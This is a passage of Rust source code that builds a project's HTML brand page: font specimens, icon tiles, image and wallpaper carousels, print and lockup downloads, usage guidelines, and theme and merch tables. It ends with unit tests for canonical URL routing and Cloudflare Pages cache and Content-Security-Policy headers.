<tr><td><code>sharbh-nf-mono</code></td><td><code>first-party-sidecar</code></td><td><code>Apache-2.0</code></td><td><code>Sharbh Nerd Font</code></td><td><code>Sharbh Mono Nerd Font Mono</code></td></tr>\n\
<tr><td><code>sharbh-go</code></td><td><code>desktop-sidecar</code></td><td><code>BSD-3-Clause</code></td><td><code>Go</code></td><td><code>Go Mono</code></td></tr>\n\
<tr><td><code>system-native</code></td><td><code>os</code></td><td><code>Host OS</code></td><td><code>system-ui</code></td><td><code>ui-monospace</code></td></tr>\n\
</tbody></table></div>\n\
<div class=\"brand-preview-box font-specimen-sans\"><strong>Sharbh Nerd Font — Normal UI Sans</strong><p>Regular, <span class=\"font-w500\">Medium</span>, <strong>Bold</strong>, and <em>Italic</em> proportional text with OpenType <code>GDEF</code> + <code>GPOS</code> (<code>kern</code> + <code>mark</code> + <code>mkmk</code>), Wave 9 Stage 2 semantic Y-only TrueType hinting (<code>gasp = 0x000F</code>, <code>MIAP</code>/<code>MIRP</code>/<code>IP</code>/<code>IUP[0]</code>), <code>1,215</code> / <code>1,234</code> glyphs, and <code>516</code> PUA icons.</p><p><code class=\"font-specimen-mono\">fn main() -&gt; Result&lt;(), Error&gt; {{ a != b &amp;&amp; c &gt;= d }}</code></p><p class=\"muted\">Devanagari <code>GSUB</code> <code>dev2</code>/<code>deva</code> (<code>akhn</code>, <code>rphf</code>, <code>blwf</code>, <code>half</code>, <code>vatu</code>, <code>cjct</code>, <code>pres</code>): शर्भ · धर्म · धर्में · स्वि · अग्नि · प्रत्यङ्गिरा</p></div>\n\
<h2>Sharbh Clean-Room Apache-2.0 Icon System</h2>\n\
<p class=\"muted\">First-party clean-room <code>Apache-2.0</code> icon system (<code>734</code> total icons: <code>55</code> Tantrh <code>U+E900..=U+E936</code>, <code>158</code> ADE UI, <code>100</code> File/Folder, and <code>421</code> Nerd v3 in <code>14.8 KiB</code> zero-dependency <code>0.25 px</code> packed vector IR; zero third-party Lucide assets). Preview locally with <code>cargo xtask icons preview</code>.</p>\n\\
<div class=\"grid-5\">\n",
        html_escape(&resolver.href("/fonts/")),
        icon("arrow-right"),
    ));
    let showcase_icons: &[(&str, &str)] = &[
        ("sharbh-mark", "Tantrh"),
        ("sharbh-trishula", "Tantrh"),
        ("shulni-lang", "Tantrh"),
        ("prangri-gui", "Tantrh"),
        ("sharbh-checkpoint", "Tantrh"),
        ("git-branch", "ADE UI"),
        ("terminal", "ADE UI"),
        ("shield", "ADE UI"),
        ("palette", "ADE UI"),
        ("sun-moon", "ADE UI"),
        ("file-rust", "File"),
        ("file-shulni", "File"),
        ("folder-src", "Folder"),
        ("file-markdown", "File"),
        ("file-toml", "File"),
    ];
    for &(id, tier) in showcase_icons {
        if let Some(svg) = crate::theme::showcase_icon(id) {
            s.push_str(&format!(
                "<div class=\"icon-tile\">{svg}<div class=\"icon-tile-meta\"><code>{id}</code><span class=\"icon-tile-tier\">{tier}</span></div></div>\n"
            ));
        }
    }
    s.push_str(
        "</div>\n<h2>Brand Asset Gallery</h2>\n\
<section class=\"brand-carousel\" aria-roledescription=\"carousel\" aria-label=\"Brand Asset Gallery\">\n\
<input class=\"carousel-radio\" type=\"checkbox\" id=\"art-manual\">\n\
<div class=\"carousel-toolbar\"><span class=\"carousel-hint\">Scroll-snap rail (0 Hz idle) &middot; Hover to zoom</span><label class=\"carousel-toggle\" for=\"art-manual\"><span class=\"carousel-dot-live\" aria-hidden=\"true\"></span> Auto-glide</label></div>\n\
<div class=\"carousel-viewport\" tabindex=\"0\">\n\
<div class=\"carousel-track\">\n",
    );
    let wide_gallery: &[(&str, &str, &str, bool, bool)] = &[
        (
            "trinity-banner.jpg",
            "Tantrh Panoramic Banner",
            "gallery-img--wide",
            true,
            false,
        ),
        (
            "social-preview.png",
            "GitHub Social Preview",
            "gallery-img--banner",
            false,
            true,
        ),
        (
            "hero.jpg",
            "Sharbh Flagship Hero",
            "gallery-img--wide",
            false,
            false,
        ),
        (
            "foundry-hero.jpg",
            "Foundry Emblem — Hybrid Wave 5 + Cobra",
            "gallery-img--wide",
            false,
            false,
        ),
        (
            "social-banner.jpg",
            "Tantrh Social Card",
            "gallery-img--wide",
            false,
            false,
        ),
        (
            "demo.gif",
            "Animated Hero Demo",
            "gallery-img--wide",
            false,
            false,
        ),
        (
            "terminal-dark.svg",
            "Terminal Preview",
            "gallery-img--svg",
            false,
            true,
        ),
        (
            "topology-dark.svg",
            "Platform Topology",
            "gallery-img--svg",
            false,
            true,
        ),
        (
            "budgets-dark.svg",
            "Target Budgets",
            "gallery-img--svg",
            false,
            true,
        ),
        (
            "typography-dark.svg",
            "Sharbh Nerd Font Specimen",
            "gallery-img--svg",
            false,
            true,
        ),
    ];
    let wide_len = wide_gallery.len();
    let mut wide_primary = String::new();
    let mut wide_clone = String::new();
    let mut wide_dots = String::new();
    for (idx, (file, label, img_cls, full_width, contain)) in wide_gallery.iter().enumerate() {
        let prev = (idx + wide_len - 1) % wide_len;
        let next = (idx + 1) % wide_len;
        let url = resolver.asset(&format!("brand/{file}"));
        let (w, h) = brand_asset_dimensions(file);
        let media_cls = match (*contain, *file) {
            (true, _) => "carousel-media carousel-media--contain",
            (false, "trinity-banner.jpg" | "hero.jpg") => "carousel-media register-b-frame",
            _ => "carousel-media",
        };
        let badge = format!("{w}&times;{h}");
        let card_cls = if *full_width {
            "carousel-slide gallery-card gallery-card--full"
        } else {
            "carousel-slide gallery-card"
        };
        wide_primary.push_str(&format!(
            "<figure id=\"brand-art-{idx}\" class=\"{card_cls}\"><div class=\"{media_cls}\"><span class=\"carousel-badge\">{badge}</span><img class=\"{img_cls}\" src=\"{url}\" alt=\"{label}\" width=\"{w}\" height=\"{h}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{label}</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{url}\">{file}</a><a class=\"carousel-btn\" href=\"#brand-art-{prev}\" aria-label=\"Previous slide\">&larr;</a><a class=\"carousel-btn\" href=\"#brand-art-{next}\" aria-label=\"Next slide\">&rarr;</a></span></figcaption></figure>\n"
        ));
        wide_clone.push_str(&format!(
            "<figure class=\"carousel-slide gallery-card\"><div class=\"{media_cls}\"><span class=\"carousel-badge\">{badge}</span><img class=\"{img_cls}\" src=\"{url}\" alt=\"\" width=\"{w}\" height=\"{h}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{label}</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" tabindex=\"-1\" href=\"{url}\">{file}</a></span></figcaption></figure>\n"
        ));
        wide_dots.push_str(&format!(
            "<a class=\"carousel-dot\" href=\"#brand-art-{idx}\">{label}</a>"
        ));
    }
    s.push_str(&format!(
        "<div class=\"carousel-group\">\n{wide_primary}</div>\n<div class=\"carousel-group carousel-group--clone\" aria-hidden=\"true\">\n{wide_clone}</div>\n</div>\n</div>\n<nav class=\"carousel-dots\" aria-label=\"Brand artwork slides\">{wide_dots}</nav>\n</section>\n<h3>Emblems &amp; Marks</h3>\n\
<section class=\"brand-carousel\" aria-roledescription=\"carousel\" aria-label=\"Emblems and Marks\">\n\
<input class=\"carousel-radio\" type=\"checkbox\" id=\"mark-manual\">\n\
<div class=\"carousel-toolbar\"><span class=\"carousel-hint\">Scroll-snap rail (0 Hz idle) &middot; Hover to zoom</span><label class=\"carousel-toggle\" for=\"mark-manual\"><span class=\"carousel-dot-live\" aria-hidden=\"true\"></span> Auto-glide</label></div>\n\
<div class=\"carousel-viewport\" tabindex=\"0\">\n\
<div class=\"carousel-track carousel-track--marks\">\n"
    ));
    let marks_gallery: &[(&str, &str, &str, &str)] = &[
        ("face.jpg", "Sharbh Face Card", "gallery-img--portrait", ""),
        ("emblem.jpg", "Sharbh Emblem", "gallery-img--square", ""),
        ("icon.jpg", "Sharbh App Icon", "gallery-img--square", ""),
        (
            "mark.svg",
            "Sharbh Mark",
            "gallery-img--square",
            " carousel-media--contain",
        ),
        (
            "mono.svg",
            "Sharbh Monochrome",
            "gallery-img--mono",
            " carousel-media--contain carousel-media--mono",
        ),
    ];
    let mark_len = marks_gallery.len();
    let mut mark_primary = String::new();
    let mut mark_clone = String::new();
    let mut mark_dots = String::new();
    for (idx, (file, label, img_cls, extra_media)) in marks_gallery.iter().enumerate() {
        let prev = (idx + mark_len - 1) % mark_len;
        let next = (idx + 1) % mark_len;
        let url = resolver.asset(&format!("brand/{file}"));
        let (w, h) = brand_asset_dimensions(file);
        let badge = format!("{w}&times;{h}");
        let reg_b = if *file == "face.jpg" {
            " register-b-frame"
        } else {
            ""
        };
        mark_primary.push_str(&format!(
            "<figure id=\"brand-mark-{idx}\" class=\"carousel-slide carousel-slide--compact gallery-card\"><div class=\"carousel-media carousel-media--square{extra_media}{reg_b}\"><span class=\"carousel-badge\">{badge}</span><img class=\"{img_cls}\" src=\"{url}\" alt=\"{label}\" width=\"{w}\" height=\"{h}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{label}</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{url}\">{file}</a><a class=\"carousel-btn\" href=\"#brand-mark-{prev}\" aria-label=\"Previous slide\">&larr;</a><a class=\"carousel-btn\" href=\"#brand-mark-{next}\" aria-label=\"Next slide\">&rarr;</a></span></figcaption></figure>\n"
        ));
        mark_clone.push_str(&format!(
            "<figure class=\"carousel-slide carousel-slide--compact gallery-card\"><div class=\"carousel-media carousel-media--square{extra_media}{reg_b}\"><span class=\"carousel-badge\">{badge}</span><img class=\"{img_cls}\" src=\"{url}\" alt=\"\" width=\"{w}\" height=\"{h}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{label}</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" tabindex=\"-1\" href=\"{url}\">{file}</a></span></figcaption></figure>\n"
        ));
        mark_dots.push_str(&format!(
            "<a class=\"carousel-dot\" href=\"#brand-mark-{idx}\">{label}</a>"
        ));
    }
    s.push_str(&format!(
        "<div class=\"carousel-group\">\n{mark_primary}</div>\n<div class=\"carousel-group carousel-group--clone\" aria-hidden=\"true\">\n{mark_clone}</div>\n</div>\n</div>\n<nav class=\"carousel-dots\" aria-label=\"Emblems and marks slides\">{mark_dots}</nav>\n</section>\n<h3>Wallpapers</h3>\n"
    ));
    let wp_total = wallpapers.len();
    let wp_desktop = wallpapers
        .iter()
        .filter(|w| w.device_kind == "desktop")
        .count();
    let wp_ultrawide = wallpapers
        .iter()
        .filter(|w| w.device_kind == "ultrawide")
        .count();
    let wp_mobile = wallpapers
        .iter()
        .filter(|w| w.device_kind == "mobile")
        .count();
    s.push_str(&format!(
        "<div class=\"wp-stage\">\n\
<input class=\"carousel-radio\" type=\"radio\" name=\"wp-filter\" id=\"wp-all\" checked>\
<input class=\"carousel-radio\" type=\"radio\" name=\"wp-filter\" id=\"wp-desktop\">\
<input class=\"carousel-radio\" type=\"radio\" name=\"wp-filter\" id=\"wp-ultrawide\">\
<input class=\"carousel-radio\" type=\"radio\" name=\"wp-filter\" id=\"wp-mobile\">\n\
<div class=\"wp-filter-bar\" role=\"group\" aria-label=\"Filter wallpapers by device\">\
<label class=\"wp-filter-pill\" for=\"wp-all\">All ({wp_total})</label>\
<label class=\"wp-filter-pill\" for=\"wp-desktop\">Desktop 16:9 ({wp_desktop})</label>\
<label class=\"wp-filter-pill\" for=\"wp-ultrawide\">Ultrawide 21:9 ({wp_ultrawide})</label>\
<label class=\"wp-filter-pill\" for=\"wp-mobile\">Mobile 9:19.5 ({wp_mobile})</label>\
</div>\n\
<section class=\"brand-carousel\" aria-roledescription=\"carousel\" aria-label=\"Wallpapers\">\n\
<input class=\"carousel-radio\" type=\"checkbox\" id=\"wp-manual\">\n\
<div class=\"carousel-toolbar\"><span class=\"carousel-hint\">Scroll-snap rail (0 Hz idle) &middot; Hover to zoom</span><label class=\"carousel-toggle\" for=\"wp-manual\"><span class=\"carousel-dot-live\" aria-hidden=\"true\"></span> Auto-glide</label></div>\n\
<div class=\"carousel-viewport\" tabindex=\"0\">\n\
<div class=\"carousel-track carousel-track--wallpapers\">\n"
    ));
    let mut wp_primary = String::new();
    let mut wp_clone = String::new();
    let mut wp_dots = String::new();
    let mut wp_rows = String::new();
    for (idx, wp) in wallpapers.iter().enumerate() {
        let prev = if wp_total == 0 {
            0
        } else {
            (idx + wp_total - 1) % wp_total
        };
        let next = if wp_total == 0 {
            0
        } else {
            (idx + 1) % wp_total
        };
        let file = html_escape(&wp.filename);
        let label = html_escape(&wp.label);
        let device = html_escape(&wp.device_label);
        let res = html_escape(&wp.resolution);
        let kind = html_escape(&wp.device_kind);
        match target {
            SiteTarget::Website => {
                let url = html_escape(&resolver.asset(&format!("wallpapers/{}", wp.filename)));
                wp_primary.push_str(&format!(
                    "<figure id=\"wp-slide-{idx}\" data-wp=\"{kind}\" class=\"carousel-slide gallery-card\"><div class=\"carousel-media\"><span class=\"carousel-badge\">{device} &middot; {res}</span><img src=\"{url}\" alt=\"{label} — {device} ({res})\" width=\"{}\" height=\"{}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{label}</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{url}\" download=\"{file}\">Download</a><a class=\"carousel-btn\" href=\"#wp-slide-{prev}\" aria-label=\"Previous slide\">&larr;</a><a class=\"carousel-btn\" href=\"#wp-slide-{next}\" aria-label=\"Next slide\">&rarr;</a></span></figcaption></figure>\n",
                    wp.width, wp.height
                ));
                wp_clone.push_str(&format!(
                    "<figure data-wp=\"{kind}\" class=\"carousel-slide gallery-card\"><div class=\"carousel-media\"><span class=\"carousel-badge\">{device} &middot; {res}</span><img src=\"{url}\" alt=\"\" width=\"{}\" height=\"{}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{label}</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" tabindex=\"-1\" href=\"{url}\" download=\"{file}\">Download</a></span></figcaption></figure>\n",
                    wp.width, wp.height
                ));
                wp_rows.push_str(&format!(
                    "<tr data-wp=\"{kind}\"><td>{device}</td><td class=\"nowrap\"><code>{res}</code></td><td>{label}</td><td><a href=\"{url}\" download=\"{file}\">{file}</a></td></tr>\n"
                ));
            }
            SiteTarget::GhPages => {
                let url = format!("https://sharbh.dev/assets/wallpapers/{file}");
                wp_primary.push_str(&format!(
                    "<figure id=\"wp-slide-{idx}\" data-wp=\"{kind}\" class=\"carousel-slide gallery-card\"><div class=\"carousel-media carousel-media--gh\"><span class=\"status-pill status-pill--accent\">{device}</span><h3>{label}</h3><p class=\"muted\"><code>{res}</code></p></div><figcaption class=\"gallery-label\"><a href=\"{url}\" rel=\"noopener noreferrer\" target=\"_blank\">{file}</a><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"#wp-slide-{prev}\" aria-label=\"Previous slide\">&larr;</a><a class=\"carousel-btn\" href=\"#wp-slide-{next}\" aria-label=\"Next slide\">&rarr;</a></span></figcaption></figure>\n"
                ));
                wp_clone.push_str(&format!(
                    "<figure data-wp=\"{kind}\" class=\"carousel-slide gallery-card\"><div class=\"carousel-media carousel-media--gh\"><span class=\"status-pill status-pill--accent\">{device}</span><h3>{label}</h3><p class=\"muted\"><code>{res}</code></p></div><figcaption class=\"gallery-label\"><a tabindex=\"-1\" href=\"{url}\" rel=\"noopener noreferrer\" target=\"_blank\">{file}</a></figcaption></figure>\n"
                ));
                wp_rows.push_str(&format!(
                    "<tr data-wp=\"{kind}\"><td>{device}</td><td class=\"nowrap\"><code>{res}</code></td><td>{label}</td><td><a href=\"{url}\" rel=\"noopener noreferrer\" target=\"_blank\">{file}</a></td></tr>\n"
                ));
            }
        }
        wp_dots.push_str(&format!(
            "<a class=\"carousel-dot\" data-wp=\"{kind}\" href=\"#wp-slide-{idx}\">{label}</a>"
        ));
    }
    let print_dark_url = html_escape(&resolver.asset("print/mark-dark.svg"));
    let print_light_url = html_escape(&resolver.asset("print/mark-light.svg"));
    let print_sticker_url = html_escape(&resolver.asset("print/sticker-diecut.svg"));
    let lockup_dark_url = html_escape(&resolver.asset("brand/lockup-dark.svg"));
    let lockup_light_url = html_escape(&resolver.asset("brand/lockup-light.svg"));
    let trinity_dark_url = html_escape(&resolver.asset("brand/trinity-lockup-dark.svg"));
    let trinity_light_url = html_escape(&resolver.asset("brand/trinity-lockup-light.svg"));
    s.push_str(&format!(
        "<div class=\"carousel-group\">\n{wp_primary}</div>\n<div class=\"carousel-group carousel-group--clone\" aria-hidden=\"true\">\n{wp_clone}</div>\n</div>\n</div>\n<nav class=\"carousel-dots\" aria-label=\"Wallpaper slides\">{wp_dots}</nav>\n</section>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Device</th><th>Resolution</th><th>Artwork</th><th>Download</th></tr></thead><tbody>\n{wp_rows}</tbody></table></div>\n</div>\n\
<h3 id=\"print-pack\">Print &amp; Sticker Vector Pack</h3>\n\
<p class=\"muted\">Print-flattened Register A vector masters for personal laptop stickers and free non-profit meetup giveaways under <a href=\"https://github.com/Tantrh/sharbh/blob/main/TRADEMARKS.md\" rel=\"noopener noreferrer\" target=\"_blank\">TRADEMARKS.md</a>.</p>\n\
<div class=\"grid-3 print-pack-grid\">\n\
<figure class=\"gallery-card\"><div class=\"carousel-media carousel-media--square carousel-media--contain print-media--dark\"><span class=\"carousel-badge\">256&times;256 &middot; SVG</span><img src=\"{print_dark_url}\" alt=\"Sharbh dark-substrate print mark\" width=\"256\" height=\"256\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Dark Substrate Mark</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{print_dark_url}\" download=\"sharbh-mark-dark.svg\">Download</a></span></figcaption></figure>\n\
<figure class=\"gallery-card\"><div class=\"carousel-media carousel-media--square carousel-media--contain print-media--light\"><span class=\"carousel-badge\">256&times;256 &middot; SVG</span><img src=\"{print_light_url}\" alt=\"Sharbh light-substrate print mark\" width=\"256\" height=\"256\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Light Substrate Mark</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{print_light_url}\" download=\"sharbh-mark-light.svg\">Download</a></span></figcaption></figure>\n\
<figure class=\"gallery-card\"><div class=\"carousel-media carousel-media--square carousel-media--contain print-media--dark\"><span class=\"carousel-badge\">300&times;300 &middot; SVG</span><img src=\"{print_sticker_url}\" alt=\"Sharbh die-cut sticker artwork with bleed and cut contour\" width=\"300\" height=\"300\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Die-Cut Sticker</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{print_sticker_url}\" download=\"sharbh-sticker-diecut.svg\">Download</a></span></figcaption></figure>\n\
</div>\n\
<h2 id=\"lockups\">Wordmarks, Tantrh Lockups &amp; Guardrails</h2>\n\
<p class=\"muted\">Official horizontal SVG lockups for documentation headers, press kits, and slide decks.</p>\n\
<div class=\"lockup-grid\">\n\
<figure class=\"gallery-card lockup-card--full\"><div class=\"lockup-stage lockup-stage--dark\"><img src=\"{trinity_dark_url}\" alt=\"Tantrh horizontal lockup for dark backgrounds\" width=\"960\" height=\"220\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Tantrh Lockup (Dark)</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{trinity_dark_url}\" download=\"trinity-lockup-dark.svg\">Download SVG</a></span></figcaption></figure>\n\
<figure class=\"gallery-card lockup-card--full\"><div class=\"lockup-stage lockup-stage--light\"><img src=\"{trinity_light_url}\" alt=\"Tantrh horizontal lockup for light backgrounds\" width=\"960\" height=\"220\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Tantrh Lockup (Light)</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{trinity_light_url}\" download=\"trinity-lockup-light.svg\">Download SVG</a></span></figcaption></figure>\n\
<figure class=\"gallery-card\"><div class=\"lockup-stage lockup-stage--dark\"><img src=\"{lockup_dark_url}\" alt=\"Sharbh horizontal wordmark lockup for dark backgrounds\" width=\"520\" height=\"128\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Sharbh Lockup (Dark)</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{lockup_dark_url}\" download=\"sharbh-lockup-dark.svg\">Download SVG</a></span></figcaption></figure>\n\
<figure class=\"gallery-card\"><div class=\"lockup-stage lockup-stage--light\"><img src=\"{lockup_light_url}\" alt=\"Sharbh horizontal wordmark lockup for light backgrounds\" width=\"520\" height=\"128\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>Sharbh Lockup (Light)</span><span class=\"carousel-actions\"><a class=\"carousel-btn\" href=\"{lockup_light_url}\" download=\"sharbh-lockup-light.svg\">Download SVG</a></span></figcaption></figure>\n\
</div>\n\
<div class=\"guardrail-grid\">\n\
<div class=\"guardrail-card guardrail-card--do\"><h3>Do</h3><ul><li>Keep at least 20 percent empty clear space around every lockup and mark.</li><li>Pair dark lockups with dark backgrounds and light lockups with light backgrounds.</li><li>Use <code>foundry-hero.jpg</code> for clean product frames and Register A diagrams.</li></ul></div>\n\
<div class=\"guardrail-card guardrail-card--dont\"><h3>Do Not</h3><ul><li>Do not stretch, skew, rotate, or recolor official lockup SVGs.</li><li>Do not place text, badges, or logos inside raster artwork.</li><li>Do not use retired legacy two-letter or three-letter prefixes in public copy.</li></ul></div>\n\
</div>\n\
<div class=\"press-strip\" aria-label=\"Press Identity Strip\">\n\
<div class=\"press-item\"><span class=\"press-lbl\">Pronunciation</span><span class=\"press-val\">SHAHRB &middot; /&#643;&#593;&#720;rb/</span></div>\n\
<div class=\"press-item\"><span class=\"press-lbl\">Core License</span><span class=\"press-val\">Apache-2.0 (DCO-only)</span></div>\n\
<div class=\"press-item\"><span class=\"press-lbl\">Canonical Tagline</span><span class=\"press-val\">Run agents locally. Keep secrets contained.</span></div>\n\
</div>\n\
<h2 id=\"origin\">Why the Name Sharbh?</h2>\n\
<div class=\"card prose\"><p>In classical Indian iconography, <strong>Sharabha</strong> (<em>Sharabheshwara</em>) is an eight-armed winged guardian that calms unchecked force. In Tantrh, Sharbh governs parallel workers through one calm, fail-closed Rust kernel.</p>\
<p class=\"muted\">Tantrh brand kits: <a href=\"https://shulni.dev/brand/\" rel=\"noopener noreferrer\" target=\"_blank\">shulni.dev/brand/</a> &middot; <a href=\"https://prangri.dev/brand/\" rel=\"noopener noreferrer\" target=\"_blank\">prangri.dev/brand/</a> &middot; <a href=\"https://mandrh.dev/brand/\" rel=\"noopener noreferrer\" target=\"_blank\">mandrh.dev/brand/</a>. Exploration drafts and social media packs are excluded from public site builds.</p></div>\n"
    ));
    if !data.community_themes.is_empty() {
        let mut rows = String::new();
        for theme in &data.community_themes {
            rows.push_str(&format!(
                "<tr><td><code>{}</code></td><td>{}</td><td><code>{}</code></td><td><code>{}</code></td></tr>\n",
                html_escape(&theme.slug),
                html_escape(&theme.name),
                html_escape(&theme.family),
                html_escape(&theme.spdx),
            ));
        }
        s.push_str(&format!(
            "<h2 id=\"community-themes\">Community Theme Packs ({})</h2>\n\
<p class=\"muted\">Auto-discovered from <code>brand/community/*.toml</code>. Permissive upstream palettes ship alongside the first-party Tantrh families.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>File Slug</th><th>Display Name</th><th>Family</th><th>SPDX</th></tr></thead><tbody>\n{rows}</tbody></table></div>\n",
            data.community_themes.len(),
        ));
    }
    if let Some(ref shop) = data.shop_catalog
        && !shop.skus.is_empty()
    {
        let mut rows = String::new();
        for sku in &shop.skus {
            let asset_cell = if let Some(file) = sku.master_svg.strip_prefix("brand/print/") {
                let url = html_escape(&resolver.asset(&format!("print/{file}")));
                format!("<a href=\"{url}\">{}</a>", html_escape(file))
            } else {
                format!("<code>{}</code>", html_escape(&sku.master_svg))
            };
            rows.push_str(&format!(
                "<tr><td>{}</td><td><code>{}</code></td><td>{}</td><td><code>{}</code></td><td>{asset_cell}</td></tr>\n",
                html_escape(&sku.title),
                html_escape(&sku.pillar),
                html_escape(&sku.register),
                html_escape(&sku.substrate),
            ));
        }
        s.push_str(&format!(
            "<h2 id=\"merch-catalog\">Staged Print Pack &amp; Merch Catalog</h2>\n\
<p class=\"muted\">Auto-discovered from <code>brand/shop/catalog.yaml</code> (state: <code>{}</code>, gate: <code>{}</code>). Paid storefront <code>sharbh.shop</code> remains unlinked until post-milestone launch.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Item</th><th>Pillar</th><th>Register</th><th>Substrate</th><th>Vector Master</th></tr></thead><tbody>\n{rows}</tbody></table></div>\n",
            html_escape(&shop.launch_state),
            html_escape(&shop.milestone),
        ));
    }
    s
}

#[cfg(test)]
mod canonical_url_tests {
    use super::{SiteTarget, UrlResolver, canonical_url};

    #[test]
    fn gh_pages_mirror_routes_canonicalize_to_sharbh_dev() {
        let gh = UrlResolver::new("https://tantrh.github.io", "/sharbh");
        let web = UrlResolver::new("https://sharbh.dev", "/");
        assert_eq!(
            canonical_url(SiteTarget::GhPages, &gh, "/"),
            "https://sharbh.dev/"
        );
        assert_eq!(
            canonical_url(SiteTarget::GhPages, &gh, "/brand/"),
            "https://sharbh.dev/brand/"
        );
        assert_eq!(
            canonical_url(SiteTarget::GhPages, &gh, "/specs/"),
            "https://sharbh.dev/docs/specs/"
        );
        assert_eq!(
            canonical_url(SiteTarget::GhPages, &gh, "/features/"),
            "https://sharbh.dev/features/"
        );
        assert_eq!(
            canonical_url(SiteTarget::GhPages, &gh, "/features/security/"),
            "https://sharbh.dev/docs/features/security/"
        );
        assert_eq!(
            canonical_url(SiteTarget::GhPages, &gh, "/audit/alacritty/"),
            "https://sharbh.dev/tools/alacritty/"
        );
        assert_eq!(
            canonical_url(SiteTarget::Website, &web, "/"),
            "https://sharbh.dev/"
        );
    }

    #[test]
    fn website_headers_mark_hashed_css_stems_immutable() {
        let base = super::render_website_headers(false, false, false, false);
        let full = super::render_website_headers(true, true, true, true);
        assert!(!base.contains("/learn/play/"));
        assert!(full.contains("/learn/play/:game/*"));
        assert_eq!(full.matches("/learn/play/").count(), 1);
        for headers in [base, full] {
            let rule_count = headers
                .lines()
                .filter(|l| l.starts_with(' ') || l.starts_with('\t'))
                .filter(|l| !l.trim().is_empty())
                .count();
            assert!(
                rule_count <= 100,
                "_headers exceeds Cloudflare Pages 100-rule limit: {rule_count}"
            );
            assert!(headers.contains("script-src 'none'"));
            assert!(
                !headers.contains(
                    "/*\n  Content-Security-Policy: default-src 'none'; script-src 'self'"
                )
            );
            assert!(headers.contains("/*\n  Content-Security-Policy: default-src 'none'; script-src 'none'; style-src 'self'; img-src 'self'; media-src 'none'; font-src 'self'; connect-src 'none'; frame-ancestors 'none'; form-action 'none'; base-uri 'none'; object-src 'none'\n  Cache-Control: no-cache, must-revalidate"));
            for stem in [
                "/assets/site.*",
                "/assets/nx.*",
                "/assets/interactive.*",
                "/assets/features.*",
                "/assets/arcade.*",
                "/assets/flagship.*",
                "/assets/pitch.*",
                "/assets/studio.*",
            ] {
                let block = format!(
                    "{stem}\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable"
                );
                assert!(
                    headers.contains(&block),
                    "missing immutable header rule for {stem}"
                );
            }
        }
    }
}
